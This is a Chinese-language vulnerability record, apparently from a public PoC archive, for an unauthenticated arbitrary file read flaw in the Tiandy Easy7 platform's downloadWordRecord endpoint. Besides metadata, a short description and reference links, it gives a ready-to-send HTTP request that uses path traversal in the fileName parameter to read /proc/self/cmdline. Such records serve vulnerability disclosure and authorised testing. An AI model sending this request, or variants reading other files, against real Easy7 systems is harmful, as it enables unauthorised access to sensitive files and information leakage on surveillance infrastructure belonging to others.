---
title: 天地伟业Easy7 downloadWordRecord 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-10-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10289.html
biupoc_url: https://poc.biu.life/ti/sn6fHbFe6f9PchDrZHeBghjYt-useMCT4LV1do7B-hlGYHoKufG8koP0gWic0tLVCR5ADX6zgGE-LjpJKKZUb56o-dVG1XT2jnnyBTv_8F1R6_eg41tEeg
references:
- https://mrxn.net/jswz/easy7-file-downloadWordRecord-file-read.html
- https://ddpoc.com/DVB-2025-10289.html
- https://www.gm7.org/archives/46904
- https://zone.ci/secarticles/wx/502366.html
- https://cn-sec.com/archives/4701388.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
---

# 天地伟业Easy7 downloadWordRecord 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sn6fHbFe6f9PchDrZHeBghjYt-useMCT4LV1do7B-hlGYHoKufG8koP0gWic0tLVCR5ADX6zgGE-LjpJKKZUb56o-dVG1XT2jnnyBTv_8F1R6_eg41tEeg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-10-23
- **PoC 状态**：Public

## 描述

天地伟业Easy7平台存在前台的任意文件读取接口，可构造请求包，读取系统内部敏感文件，造成信息泄露。

## PoC

```http
POST /Easy7/rest/file/downloadWordRecord?fileName=../../../../../../../proc/self/cmdline/ HTTP/1.1
```

独立文件：[`pocs/2025/2025_天地伟业easy7-downloadwordrecord-任意文件读取漏洞.http`](../../pocs/2025/2025_天地伟业easy7-downloadwordrecord-任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10289.html
- https://mrxn.net/jswz/easy7-file-downloadWordRecord-file-read.html
- https://ddpoc.com/DVB-2025-10289.html
- https://www.gm7.org/archives/46904
- https://zone.ci/secarticles/wx/502366.html
- https://cn-sec.com/archives/4701388.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
